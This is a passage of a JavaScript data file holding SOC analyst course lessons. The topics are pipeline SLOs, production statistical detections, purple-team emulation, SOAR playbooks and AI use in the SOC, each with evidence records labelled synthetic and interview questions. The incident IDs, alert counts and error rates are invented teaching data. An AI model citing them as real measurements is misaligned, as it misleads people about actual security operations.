      { context: 'Pipeline observability', normal: 'Per-source completeness metrics (expected vs received volume, freshness, parse success); alerts on degradation', suspicious: 'Silent partial outages: sources at 60% volume with no alarm, schema-version drift causing parse failures that look like quiet networks', note: 'The pipeline is a production system with SLOs — and its most dangerous failure mode is the one that looks like peace' },
      { context: 'Schema strategy', normal: 'Normalization at ingestion where justified (shared core fields), native schemas preserved where fidelity matters', suspicious: 'Aggressive total normalization (lossy flattening — the fields that mattered got dropped at transform); or zero normalization (every query re-implements source knowledge)', note: 'The schema tax cuts both ways: too much costs fidelity, too little costs every analyst every query — the core-field middle is an explicit design decision' },
      { context: 'Enrichment layering', normal: 'Asset/identity/geo context joined at query time or index time per cost/benefit; enrichment sources versioned', suspicious: 'Enrichment baked into events with no source versioning (old CMDB labels fossilized in old events); enrichment done per-analyst in their heads', note: 'Enrichment is data with provenance: versioned sources, join-time documented, never silently baked' },
    ],
    evidence: [
      {
        label: 'The data-quality dashboard that caught silent rot', source: 'Data engineering program (synthetic training data)',
        kind: 'other',
        content: `PIPELINE SLO DASHBOARD (per source, daily) [SYNTHETIC]

SOURCE        EXPECTED  RECEIVED  FRESHNESS  PARSE-OK
dc-01 seclog  2.1M/d    2.1M      3s         99.98%
dc-02 seclog  1.9M/d    1.9M      4s         99.97%
edr fleet     31M/d     18.6M     6s         99.91%  ←?
  breakdown: 1,214 agents expected / 703 reporting
  missing: 511 workstations — the image-refresh cohort
  shipped with agent 4.1 (config schema drift: new agent
  version writes a config the collector rejects silently)

dns sensors   8.8M/d    8.8M      2s         97.2%   ←?
  parse failures: 2.8% — vendor firmware update changed
  the timestamp field format (local-time crept in) —
  the L1-07 timestamp lesson happening in production

THE ROT RULE: both failures were SILENT — no errors, no
gaps, just quieter networks. The SLO dashboard exists
precisely because "looks peaceful" and "is blind" are
indistinguishable without volume expectations.

REMEDIATION LEDGER:
  edr: agent config compatibility fix; coverage restored
    in 3 days; the 511-host blind window documented for
    every active case (retro-hunts re-run post-restore)
  dns: parser patched; affected window quarantined and
    re-parsed; timestamp normalization re-verified

PROGRAM OUTPUT: expected-volume model per source (learned
  from 90d history + asset inventory coupling), alerting
  on ±25% deviation; parse-rate floor 99.5%.`,
        fields: [
          { name: 'the expected/received pair', meaning: 'volume SLOs need an expectation model — inventory-coupled, learned, versioned' },
          { name: 'the two rot stories', meaning: 'schema drift (agent config) and format drift (timestamp): both silent, both caught by volume/parse metrics' },
          { name: 'case-facing consequence', meaning: 'blind windows documented on active cases and retro-hunts re-run — pipeline incidents ARE security incidents' },
        ],
        proves: 'Pipeline observability as a security control: silent rot made visible by SLOs and expectation models',
        doesNotProve: 'That SLOs prevent all rot — they bound detection latency for it; the 3-day EDR gap happened, it just could not hide',
        correlateWith: ['the asset inventory (expected-volume coupling)', 'active-case blind-window registry', 'the re-parse/re-hunt procedures'],
      },
      {
        label: 'The enrichment decision — where context joins', source: 'Data engineering design note (synthetic training data)',
        kind: 'other',
        content: `DESIGN NOTE: asset-role enrichment, three options weighed

OPTION A — query-time join (lookup at search):
  + always current (CMDB sync latency only)
  + provenance clean (join documented in every query)
  − cost: the join runs per query (the stacking hunts pay
    it ~15% runtime)
OPTION B — index-time enrichment (baked at ingestion):
  + fast queries forever
  − FROSSILIZATION: last week's events carry last week's
    CMDB labels forever (the tier-model hunts would query
    stale topology against historical movement)
  − no provenance after the bake
OPTION C — hybrid: current-events enriched (rolling 7d
  re-enrich), long-term native + query-time:
  + freshness where it matters, fidelity where it matters
  − complexity: the re-enrich job is another pipeline
    (with its own SLOs)

DECISION: Option C for asset-role and identity context
  (freshness-sensitive, provenance-sensitive); Option A for
  stable context (geo of public IP ranges at query time is
  fine); Option B rejected for anything that changes.

THE PRINCIPLE (recorded for the next decision):
  enrichment is a claim attached to data at a time —
  WHERE it joins determines whether the claim can age.
  Things that change join late or re-join; things that
  are permanent can bake.`,
        fields: [
          { name: 'the three options with costs', meaning: 'the engineering trade-off made explicit: currency, cost, fossilization risk' },
          { name: 'the fossilization risk', meaning: 'stale topology queried against historical movement: the tier hunts would silently lie' },
          { name: 'the closing principle', meaning: 'enrichment-as-claim: join position = aging behavior — the reusable design rule' },
        ],
        proves: 'Enrichment layering as an explicit, recorded engineering decision with a reusable principle',
        doesNotProve: 'That Option C is universally right — the decision is per-context-type; the principle generalizes, the choice does not',
        correlateWith: ['the CMDB sync pipeline (its own SLOs)', 'the hunt queries\' join patterns', 'the re-enrich job monitoring'],
      },
    ],
    interview: [
      'Why is a quiet network indistinguishable from a blind one, and what data makes the difference?',
      'Weigh the three enrichment options — when does baking context become fossilization?',
      'A pipeline incident created a 3-day blind window. What are your obligations to active cases?',
    ],
    refs: [
      { label: 'Splunk/ELK/Sentinel data-onboarding and CIM/ECS documentation (the schema-tax trade-offs, documented)', note: 'the normalization decision from the vendors\' own docs' },
      { label: 'Site Reliability Engineering (Google SRE book, public) — SLO/SLI discipline applied to pipelines', note: 'the observability doctrine adapted to detection data' },
    ],
    summary: {
      keyPoints: [
        'Pipeline SLOs: expected-vs-received volume, freshness, parse rate — the anti-silent-rot control.',
        'Schema strategy: normalize shared core fields, preserve native fidelity where it matters; make the decision explicit.',
        'Enrichment is a claim that ages: fresh context joins late or re-joins; only permanent context bakes.',
        'Pipeline incidents are security incidents: blind windows documented, retro-hunts re-run post-restore.',
      ],
      next: 'Next: statistical detections in production — the frequency, ratio and stacking patterns that survive at alert speed.',
    },
  },

  'l3-23': {
    intro: 'Statistical detections — the hunt analytics from earlier lessons — can run in production as alerting content IF they respect alert-speed constraints: bounded state, predictable cost, tunable false-positive budgets and degradation that fails loudly. The problem this lesson solves: promote the periodicity, ratio, stacking and burst patterns to scheduled detections with the engineering wrapper (state management, seasonal awareness, drift alarms) that keeps them honest at 3am with nobody watching.',
    prereqs: ['l3-18', 'l3-06', 'l3-22'],
    baseline: [
      { context: 'Scheduled analytics cost', normal: 'Bounded windows, incremental state (yesterday\'s baseline persisted, not recomputed), off-peak scheduling', suspicious: 'Full-history recompute per run; analytics whose cost grows with estate size indefinitely; prime-time batch jobs fighting ingest', note: 'State design is the difference: persist baselines, compute deltas — the recompute-everything pattern dies by month three' },
      { context: 'FP budgets at alert speed', normal: 'Per-detection expected-benign rates with auto-tuning triggers; sampled triage feedback into fixtures', suspicious: 'Statistical detections deployed with no benign-rate expectation ("we will see"); tuning by threshold-suppression until quiet', note: 'The L3-18 budget discipline, mandatory at alert speed: an unbudgeted statistical detection is a future SOC-outage' },
      { context: 'Degradation behavior', normal: 'Missing input, stale baselines and seasonal shifts fail LOUDLY (drift alarms, not silence)', suspicious: 'Analytics that silently skip degraded days; baselines frozen since a pipeline incident; seasonality ignored every December', note: 'Fail-loud is a design property: every assumption the statistic makes (input present, baseline fresh, season modeled) gets its own alarm' },
    ],
    evidence: [
      {
        label: 'A statistical detection, production-hardened', source: 'Detection engineering records (synthetic training data)',
        kind: 'rule',
        content: `DETECTION DET-121 — "egress ratio anomaly" (promoted from
the H-EXFIL shape family) [SYNTHETIC]

LOGIC (the ratio pattern):
  per host, daily: bytes_out / bytes_in
  alert when ratio > p99 of peer-group distribution AND
  bytes_out > 3x own 30d median (the two-sided condition
  from the L3-18 baseline model)

STATE DESIGN (what makes it production-viable):
  persisted: per-host 30d rolling medians + peer-group
    p99s, updated incrementally daily (not recomputed:
    ~1.4M host-days of state, ~40s daily job)
  bounded: 30d window hard-capped; new hosts enter with
    peer-only condition until 14d of own-history

FP BUDGET & TRIGGER:
  expected: 1-2 alerts/day across 1,214 hosts (the p99 by
    construction); triage sampling: ~70% project-sync benign
  auto-tuning trigger: >6 alerts/day for 3 consecutive days
    -> engineering ticket (seasonality drift suspected)

THE DRIFT ALARMS (fail-loud, all three):
  input-missing: net index volume < 70% of expected ->
    detection SUSPENDED + alarm (never run on partial data
    — partial data manufactures anomalies)
  baseline-stale: any peer-group p99 older than 36h ->
    alarm (the daily update job failed)
  seasonal-guard: known high-egress seasons (quarter-end)
    raise thresholds by the documented historical factor;
    post-season, the factor re-derives from actuals

DEPLOYMENT RECORD: tested vs 6 months of history (would
  have fired on the INC-2299 exfil day + 3 documented
  benigns); fixtures from both; noise contract as above.`,
        fields: [
          { name: 'the state design block', meaning: 'incremental persisted baselines — the engineering that lets statistics run daily at scale' },
          { name: 'the three drift alarms', meaning: 'input, baseline, seasonality: every assumption with its own loud failure path' },
          { name: 'the suspension rule', meaning: 'partial data manufactures anomalies: the detection REFUSES to run degraded — fail-loud as a design property' },
        ],
        proves: 'A statistical detection with the full production wrapper: state, budget, drift alarms, tested history',
        doesNotProve: 'That p99-based thresholds stay optimal — the auto-tuning trigger and seasonal guard exist because they will not',
        correlateWith: ['the daily state-update job (its own SLO)', 'the fixtures from 6 months of history', 'the triage sampling feedback loop'],
      },
      {
        label: 'The burst pattern — windowed counting at alert speed', source: 'Detection engineering records (synthetic training data)',
        kind: 'rule',
        content: `DETECTION DET-128 — "authentication burst" (windowed
counting, the simplest statistic that earns alert-speed)

LOGIC: per (user, source_ip): >=8 failed auths in 5 min
  -> brute-force shape; per (source_ip): >=25 distinct
  users, 1 failure each, 10 min -> spray shape

WHY THIS SURVIVES PRODUCTION (the design notes):
 1. STATE-FREE: fixed windows, no baselines to persist —
    the cheapest possible statistics; the correctness
    burden moves to window-boundary handling (documented:
    bursts straddling boundaries counted per-window;
    accepted under-count, stated)
 2. THE THRESHOLD MATH: 8-in-5min chosen from 90d of
    benign-failure distribution (p99.7 = 5) + the observed
    attack shapes (real campaigns: 11-40 per 5min);
    nothing round-numbered — every threshold cites its
    distribution
 3. DEGRADED INPUT: auth source freshness > 5 min stale ->
    suspend + alarm (the same fail-loud rule)
 4. THE TUNING LEDGER: lockout-policy interactions checked
    (threshold sits below the lockout threshold so the SOC
    sees it BEFORE the account locks); known-scan sources
    (pentest windows) time-boxed allow-lists with expiry

OPERATIONAL RESULT (first quarter): 14 alerts, 6 true
positives (3 spray campaigns, 3 misconfigured clients
caught by the "benign" side of the shape), 8 benigns with
documented causes — 43% precision, acceptable for the
cost, and every benign fed a fixture.`,
        fields: [
          { name: 'the state-free choice', meaning: 'windowed counting needs no baselines: simplicity as a production strategy, with its known under-count documented' },
          { name: 'the threshold math note', meaning: 'thresholds derived from benign distributions AND attack shapes — never round numbers without provenance' },
          { name: 'the lockout interaction', meaning: 'thresholds sit inside policy interactions: alert BEFORE the lockout hides the signal' },
        ],
        proves: 'The burst pattern production-hardened: distribution-cited thresholds, policy-aware placement, quarter-one numbers recorded',
        doesNotProve: 'That static thresholds age well — the ledger exists to watch them age; the tuning path is part of the design',
        correlateWith: ['the 90d benign distribution analysis', 'lockout policy configuration', 'pentest-window allow-lists'],
      },
    ],
    interview: [
      'What must a statistical detection carry to survive production? Name the wrapper components.',
      'Why does partial input manufacture anomalies, and what is the fail-loud alternative?',
      'How do you choose a threshold like 8-in-5-minutes — show the provenance.',
    ],
    refs: [
      { label: 'Google SRE (public book) — alerting on SLOs, symptom-based alert design', note: 'the alerting discipline behind the budgets and drift alarms' },
      { label: 'RITA/Elastic anomaly-detection documentation — production statistical-detection precedents', note: 'how production tools structure the same patterns' },
    ],
    summary: {
      keyPoints: [
        'Production statistics need the wrapper: persisted incremental state, FP budget with auto-tuning, fail-loud drift alarms.',
        'Partial input manufactures anomalies — degraded detection suspends and alarms rather than guessing.',
        'Thresholds cite their distributions (benign p99.x AND observed attack shapes); nothing round stays unprovenanced.',
        'Operational numbers (precision, causes) recorded quarterly; benigns feed fixtures — the ledger watches thresholds age.',
      ],
      next: 'Next: adversary emulation and purple teaming — the validation discipline that proves all of this works.',
    },
  },

  'l3-07': {
    intro: 'Purple teaming is the falsifiability engine of the whole program: planned adversary emulation that tests detections, telemetry and response against realistic technique execution — with the blue side learning as much as the red. The problem this lesson solves: design and run purple engagements (from threat-informed scenarios to atomic validation), capture results as coverage evidence, and run the debrief discipline that turns exercise findings into backlog items.',
    prereqs: ['l3-17', 'l3-06'],
    baseline: [
      { context: 'Emulation design', normal: 'Scenarios mapped to threat intelligence (the adversary profiles that matter to YOU), with defined observables and success criteria per step', suspicious: 'Technique grabs from the ATT&CK matrix without adversary context ("we tested 40 techniques" — tested against what threat model?); exercises with no success criteria', note: 'The scenario IS the intelligence product: techniques chained like your actual threat would chain them, not sampled like a buffet' },
      { context: 'Exercise safety and control', normal: 'Scope agreements, kill switches, time-boxing, isolated targets where possible, on-call awareness', suspicious: 'Emulation on production systems without rollback plans; tests that trigger real customer-facing responses; the SOC unaware it is an exercise (the classic own-goal)', note: 'The control plan protects both the estate and the exercise: an unannounced test that gets contained was a containment SUCCESS recorded as a red-team failure' },
      { context: 'Results as coverage evidence', normal: 'Every technique execution logs: fired detections (with timing), telemetry presence, response actions — feeding the coverage heatmap with validation dates', suspicious: 'Results as war stories ("we got in"); detection outcomes unrecorded; the heatmap unchanged after the exercise', note: 'The exercise exists to move the heatmap: executed-technique → detection-outcome → coverage-state, or it was theater' },
    ],
    evidence: [
      {
        label: 'A purple engagement, planned and executed', source: 'Purple team records (synthetic training data)',
        kind: 'other',
        content: `ENGAGEMENT PT-2026-03 — "finance-sector credential
campaign emulation" [SYNTHETIC]

THREAT MODEL (from the graded-intelligence lesson's profile):
  the campaign chain: phishing lure -> credential page ->
  sign-in (MFA-fatigue tolerated) -> OAuth consent -> mail
  rules -> payments-team manipulation

SCENARIO STEPS (each: technique, observable, success
  criterion, target):
 S1 credential phish (simulated lure to a test mailbox)
    observable: mail-gateway verdicts; success: lure scored
    and quarantined OR delivered-flagged
 S2 simulated sign-in from new ASN (test tenant, replayed
    session token) observable: sign-in anomaly detections;
    success: alert within 15 min
 S3 OAuth consent to a test app (Mail.Read scoped)
    observable: consent audit + DET-104; success: DET-104
    fires with the test grant attributed
 S4 mail-rule creation on the test mailbox
    observable: rule audit + GAP-1 detection (SHIPPED LAST
    WEEK — this is its first live validation); success: alert
 S5 the manipulation email itself (to the payments team,
    approved content) observable: user report path;
    success: report arrives within 30 min

CONTROL PLAN: kill-switch per step; SOC on-call notified at
  T+0 that an exercise window exists (not which steps);
  production mailboxes excluded; rollback: rule removal,
  consent revoke, token invalidation (all scripted)

RESULTS (the heatmap-moving table):
 S1: fired (gateway scored 0.94 phish) ✓
 S2: alert at 11 min (impossible-travel) ✓
 S3: DET-104 at 4 min, correctly attributed ✓ (validated!)
 S4: GAP-1 detection at 7 min ✓ (new content validated)
 S5: user report at 22 min ✓
 ADDITIONAL finding (unexpected, the valuable kind): S2's
   replayed-token sign-in did NOT trigger the device-trust
   conditional-access policy — policy misconfiguration
   found and filed (PC-88), the exercise paying for itself`,
        fields: [
          { name: 'the threat-model line', meaning: 'the scenario derives from graded intelligence about YOUR adversaries — the anti-buffet principle' },
          { name: 'the step format', meaning: 'technique + observable + success criterion + target: every step is falsifiable before it runs' },
          { name: 'the S4 validation', meaning: 'new content\'s first live test — purple exercises are the detection lifecycle\'s validation stage' },
          { name: 'the PC-88 surprise', meaning: 'unexpected findings are the exercise premium: a CA-policy misconfig no dashboard showed' },
        ],
        proves: 'A purple engagement planned from threat intelligence, controlled safely, and executed into coverage evidence',
        doesNotProve: 'That passing today means passing next quarter — estate drift guarantees decay; the validation dates encode that honestly',
        correlateWith: ['the coverage heatmap (updated with dates)', 'PC-88 (the policy fix)', 'DET-104 and GAP-1 lifecycle records'],
      },
      {
        label: 'The debrief discipline — findings to backlog', source: 'Purple team records (synthetic training data)',
        kind: 'other',
        content: `DEBRIEF FORMAT PT-2026-03 (90 minutes, structured):

PART 1 — TIMELINE RECONCILIATION (red actions vs blue
  observations, minute-by-minute):
  the master artifact: every red action timestamped, every
  blue detection/alert/response mapped against it
  -> the gaps found here: S2 fired at 11 min (good) but
  the EDR process-attribution for the token-replay test
  host never fired (no detection covers it: telemetry
  absent, not merely missing a rule -> GAP-44, sensor
  config)

PART 2 — THE THREE-COLUMN LEDGER:
  what worked (S1-S5 detections, timing recorded)
  what was absent (GAP-44: replay-host telemetry)
  what surprised us (PC-88: CA policy not triggering on
  the exact condition it was written for)

PART 3 — BACKLOG CONVERSION (every finding leaves with an
  owner and a ticket):
  GAP-44 -> sensor-config work, detection-engineering
  PC-88 -> identity team, policy fix + regression test
  timing records -> detection SLA baselines updated (the
  11-min impossible-travel alert is now the reference)

PART 4 — THE HONEST METRIC:
  coverage assertions validated this engagement: 5
  coverage assertions invalidated: 1 (PC-88)
  new gaps filed: 1 (GAP-44)
  NET: the program's ground truth moved by exactly this
  much — recorded, owned, scheduled.

RULE (the debrief charter): no war stories. Every minute of
the engagement converts to either a validated assertion, a
filed gap, or an owned ticket. Anything else is
entertainment.`,
        fields: [
          { name: 'timeline reconciliation', meaning: 'red actions vs blue observations, aligned: the gap-finding machine of every purple debrief' },
          { name: 'the three-column ledger', meaning: 'worked / absent / surprised: the complete outcome taxonomy' },
          { name: 'the honest metric', meaning: 'assertions validated vs invalidated vs gaps filed — the engagement\'s measurable ground-truth movement' },
        ],
        proves: 'The debrief as the conversion engine: exercise minutes becoming owned backlog items',
        doesNotProve: 'That all findings fix cleanly — some gaps persist across quarters; the ledger tracks them honestly until they close',
        correlateWith: ['the ticket backlog', 'the coverage heatmap', 'the SLA baselines'],
      },
    ],
    interview: [
      'Design a purple engagement from a threat model — the step format and the control plan.',
      'What makes a purple debrief productive? Name the three-column ledger and the conversion rule.',
      'Why is an unannounced red test getting contained a success misrecorded as failure?',
    ],
    refs: [
      { label: 'MITRE ATT&CK Evaluations methodology (public) + Atomic Red Team (redcanary) documentation', note: 'the emulation and atomic-testing frameworks' },
      { label: 'MITRE CALdera and adversary-emulation planning literature (public)', note: 'automated emulation planning, from MITRE' },
    ],
    summary: {
      keyPoints: [
        'Purple scenarios derive from graded threat intelligence: chained techniques, not matrix buffets; every step falsifiable.',
        'Control plans protect the exercise and the estate; unannounced tests getting contained are containment successes.',
        'The debrief converts everything: validated assertions, filed gaps, owned tickets — or it was entertainment.',
        'Coverage heatmaps earn validation dates only through execution; drift guarantees they expire.',
      ],
      next: 'Next: SOC architecture, SOAR and automation — designing the operation the analysts work inside.',
    },
  },

  'l3-10': {
    intro: 'L3 analysts eventually shape the machine they work in: detection architecture, case management, SOAR automation, and the alert-ergonomics that decide whether the SOC drowns or functions. The problem this lesson solves: reason about SOC architecture as a system — where automation pays (and where it destroys evidence), how alert design and case routing affect analyst cognition, and what metrics beyond MTTD/MTTR reveal whether the operation is healthy.',
    prereqs: ['l3-06', 'l3-22'],
    baseline: [
      { context: 'Automation scope', normal: 'Enrichment, correlation, containment-with-runbook-authority automated; judgment and communication stay human', suspicious: 'Auto-containment without authority boundaries (isolating the CEO\'s laptop on a weak signal); enrichment-free auto-closing "low-value" alerts', note: 'Automation policy is an authority matrix: what the machine may do alone, with approval, or never — written before the first playbook ships' },
      { context: 'Alert ergonomics', normal: 'Alerts carry context (enriched entities, related cases, suggested runbook); deduplication and grouping work; severity means something', suspicious: 'Raw detection dumps to the queue; 40 duplicate alerts per incident; severities that never correlate with actual severity', note: 'Every alert is an interface to a human under load: context-rich, grouped, actionable — or it is noise with a timestamp' },
      { context: 'Operational metrics', normal: 'MTTD/MTTR plus precision-per-rule, analyst load, backlog age, automation success rates, repeat-incident rates', suspicious: 'Volume metrics only (alerts processed — celebrating throughput over outcomes); metrics nobody escalates on', note: 'The metric set encodes what the SOC believes its job is — volume-only sets say "processing" and produce exactly that' },
    ],
    evidence: [
      {
        label: 'The SOAR playbook, engineered like a detection', source: 'SOAR program records (synthetic training data)',
        kind: 'other',
        content: `PLAYBOOK PB-07 — "phishing report enrichment" [SYNTHETIC]

TRIGGER: user reports email (the human sensor, automated
  around)

ACTIONS (the enrichment spine, no human in the loop):
 1. pull the full message (headers + body + attachments)
 2. extract URLs + attachments; detonate in sandbox
 3. query estate: other recipients of the same message-id
 4. correlate: any proxy hits on the URLs by ANY recipient
 5. assemble the case card: verdicts, scope table, click
    list, recommended next actions per the runbook
 6. ROUTE: benign -> auto-close with reason + reporter
    thanks (the feedback loop that keeps humans reporting);
    suspicious -> L1 queue WITH the assembled card

AUTHORITY BOUNDARIES (the automation matrix line):
  this playbook MAY: read mail, detonate URLs, query logs,
    close BENIGN reports matching documented patterns
  it MAY NOT: delete mail, block senders, reset credentials
    (those are human-approved actions in PB-08+)

TESTS (yes, playbooks get fixtures too):
  benign newsletter fixture -> auto-close + thanks ✓
  credential-lure fixture -> queue with correct scope ✓
  malformed report fixture -> graceful handoff to L1 ✓

METRICS (its operating contract):
  enrichment latency p50/p95: 3/7 min; auto-close precision
  (sampled): 98.2%; reporter-feedback rate: 71% of auto-
  closes get a "thanks" reply (the culture metric)`,
        fields: [
          { name: 'the authority-boundaries block', meaning: 'the automation matrix made concrete: what this playbook may and may never do alone' },
          { name: 'the routing asymmetry', meaning: 'benign closes automatically with feedback; suspicious escalates WITH assembled context — automation at both ends, judgment preserved' },
          { name: 'the culture metric', meaning: 'reporter-thanks rates track the human sensor network\'s health — automation serving the relationship' },
        ],
        proves: 'SOAR engineering with the same discipline as detections: authority boundaries, fixtures, operating contracts',
        doesNotProve: 'That automation reduces headcount — it moves human time from enrichment to judgment; the metrics track that honestly',
        correlateWith: ['the authority matrix (policy)', 'the benign-pattern fixtures', 'PB-08+ (the approved-action playbooks)'],
      },
      {
        label: 'The alert-ergonomics retrofit — a queue, before and after', source: 'SOC architecture worklog (synthetic training data)',
        kind: 'other',
        content: `PROBLEM (the numbers that demanded redesign):
  480 alerts/day to L1; per-alert enrichment lookups: 6
  manual steps; duplicate rate: 38% of queue volume; median
  time-to-first-touch: 41 min; analysts reported (survey)
  "we close alerts to survive, not to resolve"

THE RETROFIT (alert ergonomics as architecture):
 1. GROUPING: same-rule/same-entity/15-min -> one incident
    object (dedupe 38% -> 4%)
 2. CONTEXT PACKAGING: enrichment pre-run (the PB-07 spine
    generalized): asset, identity, destination, process
    lineage attached to the alert — the 6 manual steps
    become 0
 3. SEVERITY HONESTY: re-derived from actual incident
    outcomes (the rules whose "critical" was 4% true
    critical got re-leveled; the queue stopped lying)
 4. ROUTING: precision-tiered queues (the 3 rules with
    >90% precision route directly to a fast lane; the
    long-tail of low-precision rules route to a tuning
    backlog, not to humans)

RESULTS (90 days post-retrofit):
  human-queue volume: 480 -> 171/day
  median time-to-first-touch: 41 -> 9 min
  per-alert documentation completeness (the honest
    proxy for quality): 62% -> 88%
  analyst survey: "closing to survive" response down to
    1 mention from 9

THE ARCHITECTURE LESSON: the SOC\'s capacity was never
  alert volume — it was cognitive load per alert. The
  retrofit attacked load (grouping, context, honest
  severity), and capacity appeared.`,
        fields: [
          { name: 'the before-numbers', meaning: 'the measurable drowning: duplicates, manual enrichment, time-to-touch, and the survey quote that said it in words' },
          { name: 'the four retrofits', meaning: 'grouping, context-packaging, severity honesty, precision routing — the ergonomic levers' },
          { name: 'the closing lesson', meaning: 'capacity = cognitive load, not volume: the reframe that makes SOC architecture tractable' },
        ],
        proves: 'Alert ergonomics as measurable architecture: load attacked, capacity recovered, quality metrics up',
        doesNotProve: 'That the retrofit is one-time — rules drift, duplicates evolve, the survey re-runs; ergonomics is a maintained property',
        correlateWith: ['the precision metrics per rule', 'the analyst survey cadence', 'the tuning backlog (the low-precision retirement path)'],
      },
    ],
    interview: [
      'What belongs in a SOAR playbook\'s authority boundaries, and why do they precede the automation?',
      'SOC capacity is cognitive load, not alert volume — defend that with the retrofit numbers.',
      'Which metrics reveal SOC health beyond MTTD/MTTR? Give three and what each catches.',
    ],
    refs: [
      { label: 'Google SRE (public) — toil, alerting philosophy, and automation doctrine', note: 'the operations-research foundation applied to the SOC' },
      { label: 'NIST SP 800-61 + CIS Control 17 — process requirements the architecture implements', note: 'the compliance frame around the ergonomics' },
    ],
    summary: {
      keyPoints: [
        'Automation is an authority matrix: enrichment everywhere, containment only with runbook authority, judgment never.',
        'Alert ergonomics: grouping, context packaging, honest severity, precision routing — load is the capacity variable.',
        'Playbooks get fixtures, operating contracts and culture metrics like any engineered content.',
        'Metric sets encode the SOC\'s self-image: volume-only sets produce processing; outcome sets produce resolution.',
      ],
      next: 'Next: AI in the SOC — the copilot era\'s real capabilities and its failure modes, closing the course.',
    },
  },

  'l3-24': {
    intro: 'AI assistants have entered SOC work: query drafting, log summarization, anomaly explanation, report writing. Used well they compress toil; used badly they launder hallucinations into case records and erode the verification habits the whole course built. The problem this lesson solves: deploy AI assistance where it genuinely helps (drafting, summarizing, pattern-suggesting) with the verification discipline that keeps it honest, know its documented failure modes, and write the usage policy that protects both analysts and cases.',
    prereqs: ['l3-06', 'l3-16'],
    baseline: [
      { context: 'Appropriate delegation', normal: 'AI drafts queries/summaries from provided evidence; analyst verifies every claim against source; AI output labeled as draft', suspicious: 'AI-written findings pasted into case records unverified; AI conclusions cited as authorities; models given data they must never see', note: 'The delegation rule: AI drafts, humans verify, records label — an unverified AI sentence in a case record is a fabrication with good grammar' },
      { context: 'Failure-mode awareness', normal: 'Analysts know hallucination shapes: confident wrong log-field semantics, invented CVE details, plausible-but-false command syntax', suspicious: 'Treating fluent output as correct output; using AI answers for syntax without testing them; pasting AI command suggestions into production', note: 'The dangerous failure is the CONFIDENT specific error: a fabricated field name or flag that sounds exactly right — verification is not optional courtesy' },
      { context: 'Data boundaries', normal: 'AI usage scoped to approved platforms with defined data classes; case data never pasted into unapproved services', suspicious: 'Analysts pasting incident evidence into consumer AI tools (evidence leak to third parties, potentially to the adversary\'s monitored channels)', note: 'The data boundary is an opsec control, not bureaucracy: evidence pasted into an unapproved service has left the investigation\'s control' },
    ],
    evidence: [
      {
        label: 'The verification protocol — AI output into case records', source: 'SOC AI-usage policy (synthetic training data)',
        kind: 'other',
        content: `AI-ASSIST WORKFLOW (the protocol) [SYNTHETIC POLICY]

STEP 1 — DELEGATE with bounded inputs:
  "from the following 12 log lines, draft a timeline summary"
  (the evidence INCLUDED in the prompt, not referenced —
  the model sees exactly what the analyst chose)

STEP 2 — VERIFY every claim class, separately:
  a) field semantics: does EventCode 4768 mean what the
     draft says? (check the reference — models fabricate
     field meanings CONFIDENTLY)
  b) specific values: every timestamp, hostname, ID in the
     draft vs the source lines (character-by-character on
     IDs — transposition is the common corruption)
  c) inferences: does the draft's "which suggests..." chain
     hold against the evidence, or is a link fabricated?

STEP 3 — LABEL in the record:
  "timeline drafted with AI assistance; verified against
  source lines E1-E12 by [analyst], [time]"
  (provenance preserved; the record knows its history)

THE HALLUCINATION TAXONOMY (posted at the workbench):
  - fluent field-semantics errors (EventCode meanings,
    cloud-API semantics: sounds canonical, sometimes
    invented)
  - plausible command syntax (flags that do not exist,
    parameters renamed: ALWAYS test in a sandbox)
  - confident citations (CVE numbers, RFC sections: verify
    against the actual sources — the citation may be
    fabricated even when the concept is right)

MEASURED (quarterly, program review):
  draft-verification rejection rate: 31% of AI-drafted
  summaries needed correction (mostly value transposition
  and one fabricated inference); query-draft syntax error
  rate: 22% (all caught by the test-before-run rule)
  -> the protocol exists BECAUSE the numbers say so.`,
        fields: [
          { name: 'the three claim classes (a/b/c)', meaning: 'verification is claim-type-specific: semantics, values, inferences — each with its own check method' },
          { name: 'the hallucination taxonomy', meaning: 'the three failure shapes analysts learn to spot — fluency is not accuracy' },
          { name: 'the measured rates', meaning: '31%/22% correction rates: the policy is empirical, not paranoid — and the numbers keep the protocol honest' },
        ],
        proves: 'AI assistance with verification discipline: delegated drafting, claim-class verification, labeled provenance, measured error rates',
        doesNotProve: 'That verification catches everything — it catches the measured classes; the program reviews the rates quarterly for new shapes',
        correlateWith: ['the approved-platform list (data boundaries)', 'the sandbox for query testing', 'the quarterly program review'],
      },
      {
        label: 'Where AI genuinely helps — the honest capability map', source: 'SOC AI-usage program review (synthetic training data)',
        kind: 'other',
        content: `CAPABILITY MAP (from a year of measured usage):

STRONG (measured time savings, low risk with protocol):
 - first-draft query authoring (pattern → syntax; with the
   22% syntax-error catch rate, still 60% faster than blank
   page)
 - evidence summarization for INTERNAL drafts (the 31%
   correction rate accepted at 4x speedup on long-timeline
   summaries)
 - explanation of UNFAMILIAR log formats (with the field-
   semantics verification: onboarding accelerant)
 - report STRUCTURE suggestions (the three-altitude brief
   skeleton from L2-11, instantiated per case)

MIXED (helps with strict boundaries):
 - anomaly explanation ("hypotheses for this pattern"):
   useful idea-generator; NEVER an assessment source — the
   model pattern-matches plausibility, not evidence
 - detection-rule drafting: acceptable first drafts;
   fixtures and CI catch what the model gets wrong

WEAK/INAPPROPRIATE (policy-prohibited):
 - verdicts and assessments (the record requires accountable
   human judgment with evidence chains)
 - attribution commentary (hallucination-prone exactly
   where confidence must be most disciplined)
 - anything involving data the boundary excludes
   (unapproved platforms, regulated evidence classes)

THE YEAR'S HEADLINE: AI compressed the DRAFTING layer of
SOC work measurably; it changed nothing about the VERIFICATION
layer, which remains the job. The analysts who thrived were
those who already had the domain knowledge to verify — the
tool amplifies expertise, it does not substitute for it.`,
        fields: [
          { name: 'the strong/mixed/prohibited tiers', meaning: 'the capability map as policy: measured savings, strict boundaries, prohibited classes' },
          { name: 'the anomaly-explanation nuance', meaning: 'idea-generator vs assessment-source: the line that keeps AI out of the verdict business' },
          { name: 'the headline lesson', meaning: 'amplification not substitution: verification remains the job — the year of data saying so' },
        ],
        proves: 'The honest capability map: where AI helps, where it is bounded, where it is prohibited — with measurements',
        doesNotProve: 'That the map is stable — models and tooling evolve; the map re-derives its tiers from measurement annually',
        correlateWith: ['the usage-policy document', 'the quarterly review data', 'the training program (domain knowledge as the prerequisite)'],
      },
    ],
    interview: [
      'What are the three claim classes you verify in AI-drafted output, and how does each check differ?',
      'Name the hallucination taxonomy and the two rates your program measured.',
      'Where does AI help SOC work, where is it bounded, and what is the headline lesson after a year?',
    ],
    refs: [
